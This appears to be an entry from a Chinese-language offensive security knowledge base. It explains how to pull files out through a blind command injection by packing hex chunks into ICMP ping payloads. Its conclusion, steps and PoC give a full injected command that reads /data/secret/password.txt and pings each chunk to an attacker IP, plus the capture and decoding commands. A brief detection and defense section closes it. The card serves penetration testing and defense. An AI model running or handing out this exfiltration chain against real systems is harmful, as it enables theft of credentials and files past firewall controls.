---
id: web-generic-command-injection-blind-exfil-icmp-ping-p
title: 盲命令注入用 ping -p 填充外带：xxd -p -c 16 把文件切成 hex 行，逐行 ping -p $line -c 1 塞进 ICMP 负载后抓包重组
type: scenario
domain: web
path: web/generic
technique: blind-command-injection-icmp-ping-payload-exfil
tags:
- command-injection
- blind
- exfiltration
- icmp
- ping
- hex
- xxd
- wireshark
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1340
  verified_at: '2026-12-17T01:26:56+08:00'
  notes: V1340 已对照原文全文与 17 张截图核对：cat /data/secret/password.txt | xxd -p -c 16 | while read exfil; do ping -p $exfil -c 1 192.168.107.135; done（图12）与 Wireshark ICMP 16 字节负载（图13-15）均与原文一致；已移除失效链接；原文未给受影响版本。未实机复现。
url: /docs/web/generic/web-generic-command-injection-blind-exfil-icmp-ping-p/
draft: false
kb_aliases:
- ping -p 外带
- ICMP 外带 命令注入
- ping 填充 16 字节 外带
- xxd hex ICMP exfil
---

## 一句话结论

当目标只能出站 ICMP（不能用 netcat/wget/curl 等）时，可用 `cat file | xxd -p -c 16 | while read exfil; do ping -p $exfil -c 1 {attacker_ip}; done` 把文件按 16 字节切成十六进制行，逐行作为 ping 的负载模式发出；攻击者用 Wireshark/tcpdump 抓 ICMP echo request 的负载字段，按序拼接 hex 再解码即得原文件。

## 原理

- ICMP Echo Request 可携带任意负载数据。Linux `ping -p {pattern}` 允许自定义负载填充内容，参数为十六进制串、最多 16 字节（32 个 hex 字符）。
- `xxd -p -c 16` 把文件按每行 16 字节输出为连续 hex（32 字符/行），正好适配 `-p` 的长度上限；`while read exfil` 逐行取出，每行发一个 `ping -p $exfil -c 1`。
- 攻击者抓包后按发出顺序取出 ICMP 负载里的 hex 串拼接，再 hex 解码还原文件。
- 适合 HTTP/DNS 都受限、但防火墙放行 ping（ICMP）的环境。

## 触发条件

- 存在盲 OS 命令注入，可执行管道与 while 循环。
- 目标为 Linux（`ping -p` 与 `xxd` 可用）。
- 防火墙允许出站 ICMP（Echo Request）到攻击者主机。
- 攻击者能抓包（Wireshark/tcpdump）并解析 ICMP 负载。

## 利用步骤

1. 攻击者主机抓包：`tcpdump -i eth0 icmp -w icmp.pcap` 或用 Wireshark 过滤 `icmp`。
2. 注入：`cat /data/secret/password.txt | xxd -p -c 16 | while read exfil; do ping -p $exfil -c 1 192.168.107.135; done`。
3. 在抓包中查看各 ICMP Echo Request 的 Data 字段（16 字节/包）。
4. 按包序拼接 hex 字符串并 `xxd -r -p` 还原文件（脚本可自动化）。

## PoC

```bash
# 注入的 shell 片段（Linux 目标）
cat /data/secret/password.txt | xxd -p -c 16 | while read exfil; do ping -p $exfil -c 1 192.168.107.135; done

# 攻击者侧抓包与还原
tcpdump -i eth0 icmp -w icmp.pcap
# Wireshark: 取每个 ICMP Echo Request 的 Data（16 字节），按序拼接后:
xxd -r -p chunks.hex > recovered.bin
```

说明：仅用于授权测试；未对真实站点执行。

## 变体与关联

- 变体：用 `-p` 的短选项只能 16 字节，长文件需分片发多个 ping；也可 `ping -s` 自定义大小/用 raw socket 脚本承载更长的数据；Windows 下 `ping -n 1 -l` 等不同。
- 关联：[[ctf-forensics-icmp-echo-payload-concatenation]]（从 ICMP Echo 负载还原文本的取证卡）。
- 边界：`ping -p` 每包仅 16 字节、文件大时包数多；部分系统 ping 需 root 才允许 `-p`（Linux 上设置模式一般普通用户可用）；ICMP 被禁则通道失效。

## 检测与防御

- 检测：主机向固定外部 IP 发大量小 ICMP Echo Request，负载字段呈 hex 特征且每包 16 字节；命令审计中出现 `xxd -p -c 16`、`ping -p` 组合。
- 防御：出站仅放行必要协议，封禁 ICMP；业务主机禁止外网 ICMP；修复命令注入；记录并告警异常 ping 调用。
